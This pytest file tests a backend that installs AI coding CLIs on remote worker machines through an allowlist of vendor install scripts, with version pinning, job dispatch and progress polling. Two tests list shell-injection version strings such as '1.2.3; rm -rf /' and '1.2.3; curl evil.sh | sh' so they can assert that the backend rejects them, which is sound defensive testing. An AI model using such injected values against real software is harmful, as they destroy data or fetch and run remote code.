"""Machine details + remote engine installation (docs/worker-engines-api.md)."""
from __future__ import annotations

import asyncio
import sys
from pathlib import Path
from types import SimpleNamespace

import pytest
import sqlalchemy as sa
from fastapi import HTTPException

sys.path.insert(0, str(Path(__file__).resolve().parent.parent))

from app.db import Base  # noqa: E402
from app.models import Runner  # noqa: E402
from app.runners import installs as installs_mod  # noqa: E402
from app.runners.hub import RunnerConn, RunnerHub  # noqa: E402


class FakeWS:
    def __init__(self) -> None:
        self.sent: list[dict] = []

    async def send_json(self, message: dict) -> None:
        self.sent.append(message)

    async def close(self, code: int = 1000) -> None:
        return None


def install_body(engines, **extra):
    from app.api.routes.schemas import EngineInstallIn
    return EngineInstallIn(engines=engines, **extra)


async def scenario_db(tmp_path, monkeypatch):
    """A fresh database for the application (like app_harness, minus the queue);
    the module globals are monkeypatched so every other test keeps its own DB."""
    from sqlalchemy.ext.asyncio import async_sessionmaker, create_async_engine

    from app import db as db_mod
    engine = create_async_engine(f"sqlite+aiosqlite:///{tmp_path / 'runners.db'}")
    monkeypatch.setattr(db_mod, "engine", engine)
    monkeypatch.setattr(db_mod, "SessionLocal",
                        async_sessionmaker(engine, expire_on_commit=False))
    async with engine.begin() as conn:
        await conn.run_sync(Base.metadata.create_all)
    await db_mod.init_db()
    return engine


async def create_runner(name: str = "box") -> str:
    from app.api.routes.runners import create_runner
    from app.db import session_scope

    out = await create_runner(SimpleNamespace(name=name, tag_ids=None))
    async with session_scope() as db:
        await db.execute(sa.update(Runner).where(Runner.id == out["id"])
                         .values(capabilities={"engines": [{"name": "claude"}],
                                               "host": "stored"}))
    return out["id"]


def test_install_recipes_are_the_allowlist():
    from app.engines.registry import install_recipe, installable_names

    assert installable_names() == ["claude", "codex", "copilot", "qwen", "opencode", "gemini"]
    assert install_recipe("demo") is None and install_recipe("custom") is None
    assert install_recipe("nope") is None and install_recipe("") is None
    recipe = install_recipe("claude")
    assert recipe["verify"] == ["claude", "--version"]
    assert "manager" not in recipe and "package" not in recipe   # no package manager default
    recipe["verify"] = ["tampered"]             # copies — the registry stays safe
    assert install_recipe("claude")["verify"] == ["claude", "--version"]


def test_recipes_install_with_the_vendor_script_not_with_a_package_manager():
    """The whole point of the change: `curl -fsSL … | sh`, never `nash`/`npm` by
    default. npm survives only where the vendor publishes no script at all."""
    from app.engines.registry import INSTALL_RECIPES

    scripts = {name for name, recipe in INSTALL_RECIPES.items()
               if recipe["method"] == "script"}
    assert scripts == {"claude", "codex", "copilot", "qwen", "opencode"}
    for name in scripts:
        command = INSTALL_RECIPES[name]["command"]
        assert command.startswith("curl -fsSL https://"), (name, command)
        assert command.count("|") == 1 and command.rstrip().endswith(("sh", "bash")), command
        assert "npm" not in command and "nash" not in command
    # Gemini CLI has no installer script from Google — npm is the only official path
    gemini = INSTALL_RECIPES["gemini"]
    assert gemini["method"] == "package" and gemini["manager"] == "npm"
    assert gemini["note"]


def test_every_recipe_pins_a_version_the_way_its_installer_expects():
    from app.engines.registry import check_version, resolve_install_spec

    assert check_version("") == ""
    assert resolve_install_spec("claude", "1.2.3")["command"] == (
        "curl -fsSL https://claude.ai/install.sh | bash -s -- 1.2.3")
    assert resolve_install_spec("codex", "0.40.0")["command"] == (
        "curl -fsSL https://chatgpt.com/codex/install.sh | sh -s -- --release 0.40.0")
    assert resolve_install_spec("codex")["env"] == {"CODEX_NON_INTERACTIVE": "1"}
    assert resolve_install_spec("copilot", "1.0.0")["command"].endswith("VERSION=1.0.0 bash")
    assert resolve_install_spec("qwen", "0.33.1")["command"].endswith(
        "--version 0.33.1")
    assert resolve_install_spec("gemini", "0.42.0")["command"] == (
        "npm install -g @google/gemini-cli@0.42.0")
    # latest = the bare command, no version token left in it
    assert "{version}" not in resolve_install_spec("claude")["command"]
    # the spec the worker receives is finished: command + verify + dirs
    spec = resolve_install_spec("opencode")
    assert spec["method"] == "script" and spec["verify"] == ["opencode", "--version"]
    assert spec["dirs"] == ["$HOME/.opencode/bin"] and spec["source"]


def test_a_version_that_could_inject_a_shell_is_refused():
    from app.engines.registry import check_version

    for bad in ("1.2.3; rm -rf /", "$(curl evil.sh)", "1.2 && echo x", "a b", "`id`",
                "1.2\nsh", "-rf", "", ""):
        if bad == "":
            assert check_version(bad) == ""        # empty = latest
            continue
        with pytest.raises(ValueError):
            check_version(bad)


def test_worker_version_gate():
    from app.engines.registry import INSTALL_MIN_WORKER_VERSION, worker_supports_install

    assert worker_supports_install(INSTALL_MIN_WORKER_VERSION) is True
    assert worker_supports_install("1.9") is True and worker_supports_install("2.0") is True
    assert worker_supports_install("1.7") is False
    assert worker_supports_install("") is False and worker_supports_install("abc") is False


def test_machine_details_live_and_cached(tmp_path, monkeypatch):
    from app.api.routes import runners as routes

    async def run():
        engine = await scenario_db(tmp_path, monkeypatch)
        try:
            runner_id = await create_runner()
            snapshot: dict = {"other": {"capabilities": {}, "busy": 0, "connected_at": "x"}}
            monkeypatch.setattr(routes, "hub", SimpleNamespace(
                snapshot=lambda: snapshot, get=lambda _rid: None))

            detail = await routes.get_runner(runner_id)
            assert detail["engines"] == [{"name": "claude"}], "last stored hello wins"
            assert detail["engines_live"] is False
            assert detail["host"] == "stored"
            assert detail["worker"] == {"connected_at": None, "allow_install": False,
                                        "install_supported": False}
            assert detail["install_in_progress"] is None and detail["install_last"] is None
            assert detail["install_methods"]["claude"]["command"] == (
                "curl -fsSL https://claude.ai/install.sh | bash")
            assert detail["agents"] == 0 and detail["commands"] == 0
            assert detail["tags"] == []

            # online: live capabilities win, missing allow_install (old worker) -> false
            snapshot[runner_id] = {"busy": 1, "connected_at": "2026-12-28T10:00:00+00:00",
                                   "capabilities": {"engines": [{"name": "codex"}],
                                                    "host": "live"}}
            live = await routes.get_runner(runner_id)
            assert live["engines"] == [{"name": "codex"}] and live["engines_live"] is True
            assert live["host"] == "live" and live["online"] is True and live["busy"] == 1
            assert live["worker"]["allow_install"] is False
            # a worker that reports no version cannot run the resolved command
            assert live["worker"]["install_supported"] is False

            snapshot[runner_id]["capabilities"].update({"allow_install": True,
                                                        "version": "1.8"})
            worker = (await routes.get_runner(runner_id))["worker"]
            assert worker["allow_install"] is True and worker["install_supported"] is True
            snapshot[runner_id]["capabilities"]["version"] = "1.7"
            assert (await routes.get_runner(runner_id))["worker"]["install_supported"] is False

            with pytest.raises(HTTPException) as exc:
                await routes.get_runner("nope")
            assert exc.value.status_code == 404
        finally:
            await engine.dispose()

    asyncio.run(run())


def test_install_dispatches_a_job_and_polls_it(tmp_path, monkeypatch):
    from app.api.routes import runners as routes
    from app.db import session_scope
    from app.runners.hub import hub

    async def run():
        engine = await scenario_db(tmp_path, monkeypatch)
        try:
            runner_id = await create_runner()
            real_hub = RunnerHub()
            monkeypatch.setattr(hub, "_conns", real_hub._conns)
            socket = FakeWS()
            await real_hub.attach(RunnerConn(runner_id=runner_id, ws=socket,
                                             capabilities={"allow_install": True,
                                                           "version": "1.8"}))
            published: list[dict] = []

            async def publish(topic, message):
                published.append((topic, message))
            monkeypatch.setattr(routes.bus, "publish", publish)

            accepted = await routes.install_runners_engines(runner_id, install_body(
                ["claude", "codex"], version="1.2.3"))
            assert accepted["status"] == "dispatched" and accepted["runner_id"] == runner_id
            assert accepted["engines"] == ["claude", "codex"]
            assert accepted["version"] == "1.2.3" and accepted["timeout_s"] == 900.0

            # the worker gets the finished installer command per engine (WORKER_SPEC §1)
            for _ in range(200):
                if socket.sent:
                    break
                await asyncio.sleep(0.01)
            payload = socket.sent[0]["payload"]
            assert payload["kind"] == "engine_install"
            assert payload["turn_id"] == accepted["job_id"]
            assert payload["timeout_s"] == 900.0
            assert [spec["name"] for spec in payload["engines"]] == ["claude", "codex"]
            assert payload["engines"][0]["command"] == (
                "curl -fsSL https://claude.ai/install.sh | bash -s -- 1.2.3")
            assert payload["engines"][0]["method"] == "script"
            assert payload["engines"][0]["verify"] == ["claude", "--version"]
            assert payload["engines"][0]["version"] == "1.2.3"
            assert payload["engines"][0]["dirs"] == ["$HOME/.local/bin"]
            assert payload["engines"][1]["command"] == (
                "curl -fsSL https://chatgpt.com/codex/install.sh | sh -s -- --release 1.2.3")
            assert payload["engines"][1]["env"] == {"CODEX_NON_INTERACTIVE": "1"}
            assert all("manager" not in spec for spec in payload["engines"])
            assert accepted["specs"][0]["command"] == payload["engines"][0]["command"]

            # a second install on the same machine is refused while this one runs
            with pytest.raises(HTTPException) as busy:
                await routes.install_runners_engines(runner_id, install_body(["qwen"]))
            assert busy.value.status_code == 409
            assert "already running" in busy.value.detail
            assert routes.install_jobs.progress_for(runner_id).job_id == accepted["job_id"]

            # progress events land in the record AND on the global bus
            callback = real_hub.get(runner_id).handlers[accepted["job_id"]]
            for event in (
                {"kind": "engine_install_progress", "engine": "claude", "phase": "installing",
                 "message": "curl -fsSL https://claude.ai/install.sh | bash -s -- 1.2.3",
                 "at": "2026-12-28T10:00:01+00:00"},
                {"kind": "engine_install_progress", "engine": "claude", "phase": "output",
                 "message": "downloading claude 1.2.3", "at": "2026-12-28T10:00:02+00:00"},
            ):
                await callback(event)
            topic, step = published[-1]
            assert topic == "global"
            assert step["kind"] == "runner.engine_install" and step["status"] == "running"
            assert step["engine"] == "claude" and step["phase"] == "output"
            assert step["message"] == "downloading claude 1.2.3"

            real_hub.get(runner_id).inflight[accepted["job_id"]].set_result({
                "kind": "engine_install", "status": "succeeded", "exit_code": 0,
                "engines_out": [{"name": "claude"}]})

            # the dispatch task finalises the job — give the loop a few turns
            for _ in range(200):
                if routes.install_jobs.get(runner_id, accepted["job_id"]).done:
                    break
                await asyncio.sleep(0.01)

            polled = await routes.get_runner_install_job(runner_id, accepted["job_id"])
            assert polled["status"] == "succeeded"
            assert polled["finished_at"] is not None
            assert polled["result"]["engines_out"] == [{"name": "claude"}]
            assert [step["phase"] for step in polled["progress"]] == ["installing", "output"]
            assert polled["progress"][1]["message"] == "downloading claude 1.2.3"
            assert published[-1][1]["finished"] is True
            assert published[-1][1]["status"] == "succeeded"
            assert published[-1][1]["finished_at"] is not None
            assert published[-1][1]["result"]["engines_out"][0]["name"] == "claude"

            # ...and the machine keeps it as `install_last`, so a panel opened
            # later can still say what happened
            detail = await routes.get_runner(runner_id)
            assert detail["install_in_progress"] is None
            assert detail["install_last"]["status"] == "succeeded"
            assert detail["install_last"]["job_id"] == accepted["job_id"]
            assert [step["phase"] for step in detail["install_last"]["progress"]] == [
                "installing", "output"]
            assert detail["install_methods"]["codex"]["command"] == (
                "curl -fsSL https://chatgpt.com/codex/install.sh | sh")
            assert detail["worker"]["install_supported"] is True

            # the machine is free again, and no job is "in progress"
            async with session_scope() as db:
                await db.execute(sa.delete(Runner).where(Runner.id != runner_id))
            detail = await routes.get_runner(runner_id)
            assert detail["install_in_progress"] is None
            with pytest.raises(HTTPException) as gone:
                await routes.get_runner_install_job(runner_id, "no-such-job")
            assert gone.value.status_code == 404
            await real_hub.detach(real_hub.get(runner_id))
        finally:
            await engine.dispose()

    asyncio.run(run())


def test_install_job_store_rules():
    install_store = installs_mod.InstallJobs(ring=3)
    runner_id = "r1"
    first = install_store.new(runner_id, ["claude"], None, 900.0)
    second = install_store.new(runner_id, ["codex"], "2.0", 60.0)
    third = install_store.new(runner_id, ["qwen"], None, 900.0)
    fourth = install_store.new(runner_id, ["gemini"], None, 900.0)

    # the ring keeps only the newest jobs; jobs never leak across machines
    assert install_store.get(runner_id, first.job_id) is None
    assert install_store.get(runner_id, second.job_id) is not None
    assert install_store.get("someone-else", fourth.job_id) is None
    assert install_store.progress_for(runner_id) is second
    assert install_store.progress_for("r2") is None

    install_store.on_progress(third, {"engine": "qwen", "phase": "checking",
                                      "message": "m", "at": "t"})
    assert third.status == "running" and third.progress == [
        {"engine": "qwen", "phase": "checking", "message": "m", "at": "t"}]
    install_store.finish(third, {"status": "refused"}, "refused")
    assert third.out()["status"] == "refused" and third.out()["finished_at"]
    assert install_store.progress_for(runner_id) is second

    # the newest finished job of a machine: what a reopened panel explains itself with
    assert install_store.last_for(runner_id) is third
    assert install_store.last_status() == {runner_id: "refused"}
    assert third.failed and third.error() == ""
    install_store.finish(fourth, {"status": "failed", "error": "exit code 1: no such release"},
                         "failed")
    assert install_store.last_for(runner_id) is fourth
    assert fourth.failed and "no such release" in fourth.error()
    assert fourth.last_out()["error"] == "exit code 1: no such release"
    assert install_store.last_status()[runner_id] == "failed"
    assert install_store.last_for("r2") is None


def test_a_chatty_installer_never_grows_the_record_without_bound():
    """`curl | sh` can print thousands of lines: the tail is what matters, so the
    oldest streamed output goes first and the phase milestones stay."""
    store = installs_mod.InstallJobs(ring=3)
    job = store.new("r1", ["claude"], None, 900.0)
    for index in range(installs_mod.PROGRESS_CAP + 50):
        store.on_progress(job, {"engine": "claude", "phase": "output",
                                "message": f"line {index}", "at": str(index)})
    store.on_progress(job, {"engine": "claude", "phase": "done",
                            "message": "installed", "at": "z"})
    assert len(job.progress) == installs_mod.PROGRESS_CAP
    assert job.progress[-1]["phase"] == "done"
    messages = [step["message"] for step in job.progress]
    assert "line 0" not in messages and "line 10" not in messages
    assert messages[-2] == f"line {installs_mod.PROGRESS_CAP + 49}"


def test_a_result_is_trimmed_for_the_views_and_the_ws():
    store = installs_mod.InstallJobs(ring=3)
    job = store.new("r1", ["claude"], None, 900.0)
    store.finish(job, {"status": "failed", "error": "exit code 1",
                       "text": "x" * 50_000,
                       "engines_out": [{"name": "claude", "error": "exit code 1",
                                        "output_tail": "y" * 30_000}]}, "failed")
    out = job.last_out()
    assert len(out["result"]["text"]) == 4000
    assert len(out["result"]["engines_out"][0]["output_tail"]) == 2000
    assert out["error"] == "exit code 1"


def test_install_validation_and_conflicts(tmp_path, monkeypatch):
    from app.api.routes import runners as routes

    class OfflineHub:
        def get(self, runner_id):
            return None

    async def run():
        engine = await scenario_db(tmp_path, monkeypatch)
        try:
            runner_id = await create_runner()
            monkeypatch.setattr(routes, "hub", OfflineHub())

            with pytest.raises(HTTPException) as missing:      # 404 comes first
                await routes.install_runners_engines("nope", install_body(["claude"]))
            assert missing.value.status_code == 404

            with pytest.raises(HTTPException) as unknown:      # 400 even when offline
                await routes.install_runners_engines(runner_id, install_body(["claude", "npm"]))
            assert unknown.value.status_code == 400
            assert "npm" in unknown.value.detail

            with pytest.raises(HTTPException) as dupe:         # duplicates rejected
                await routes.install_runners_engines(runner_id, install_body(["claude", "claude"]))
            assert dupe.value.status_code == 400
            assert "duplicate" in dupe.value.detail

            with pytest.raises(HTTPException) as offline:
                await routes.install_runners_engines(runner_id, install_body(["claude"]))
            assert offline.value.status_code == 409
            assert "offline" in offline.value.detail

            # a version that is not a bare release token never reaches a shell line
            with pytest.raises(HTTPException) as injected:
                await routes.install_runners_engines(
                    runner_id, install_body(["claude"], version="1.2.3; curl evil.sh | sh"))
            assert injected.value.status_code == 400
            assert "bare release token" in injected.value.detail

            # online, but the worker there predates the resolved command
            monkeypatch.setattr(routes, "hub",
                                SimpleNamespace(get=lambda _rid: SimpleNamespace(
                                    capabilities={"version": "1.7"})))
            with pytest.raises(HTTPException) as old_worker:
                await routes.install_runners_engines(runner_id, install_body(["claude"]))
            assert old_worker.value.status_code == 409
            assert "update it on that machine" in old_worker.value.detail
            assert routes.install_jobs.progress_for(runner_id) is None

            # online and new enough, but one job is already in flight
            monkeypatch.setattr(routes, "hub",
                                SimpleNamespace(get=lambda _rid: SimpleNamespace(
                                    capabilities={"version": "1.8"})))
            job = routes.install_jobs.new(runner_id, ["claude"], None, 900.0)
            with pytest.raises(HTTPException) as busy:
                await routes.install_runners_engines(runner_id, install_body(["qwen"]))
            assert busy.value.status_code == 409
            assert "already running" in busy.value.detail
            install_store_jobs = routes.install_jobs
            install_store_jobs._jobs.pop(job.job_id, None)
        finally:
            await engine.dispose()

    asyncio.run(run())


def test_details_and_install_routes_are_registered():
    from app.api.routes.runners import router

    paths = {(method, route.path) for route in router.routes
             for method in getattr(route, "methods", set())}
    assert ("GET", "/runners/{runner_id}") in paths
    assert ("POST", "/runners/{runner_id}/engines/install") in paths
    assert ("GET", "/runners/{runner_id}/engines/install/{job_id}") in paths

def test_machine_details_report_a_running_install_and_the_allowlist(tmp_path, monkeypatch):
    """GET detail shows `install_in_progress` + `worker.allow_install`; POST rejects
    an engine outside the allowlist (400), including `demo`/`custom` (even offline)."""
    from app.api.routes import runners as routes
    from app.api.routes.schemas import EngineInstallIn

    class OfflineHub:
        def snapshot(self):
            return {}

        def get(self, runner_id):
            return None

    async def run():
        engine = await scenario_db(tmp_path, monkeypatch)
        try:
            runner_id = await create_runner()
            monkeypatch.setattr(routes, "hub", OfflineHub())

            job = routes.install_jobs.new(runner_id, ["claude"], None, 900.0)
            detail = await routes.get_runner(runner_id)
            assert detail["install_in_progress"] == {
                "job_id": job.job_id, "engines": ["claude"], "started_at": job.started_at}
            assert detail["install_last"] is None
            assert detail["engines_live"] is False

            with pytest.raises(HTTPException) as demo:
                await routes.install_runners_engines(runner_id, EngineInstallIn(engines=["demo"]))
            assert demo.value.status_code == 400 and "demo" in demo.value.detail

            with pytest.raises(HTTPException) as custom:
                await routes.install_runners_engines(runner_id, EngineInstallIn(engines=["custom"]))
            assert custom.value.status_code == 400 and "custom" in custom.value.detail

            with pytest.raises(HTTPException) as offline:
                await routes.install_runners_engines(runner_id, EngineInstallIn(engines=["claude"]))
            assert offline.value.status_code == 409
            assert "offline" in offline.value.detail

            routes.install_jobs._jobs.pop(job.job_id, None)
        finally:
            await engine.dispose()

    asyncio.run(run())
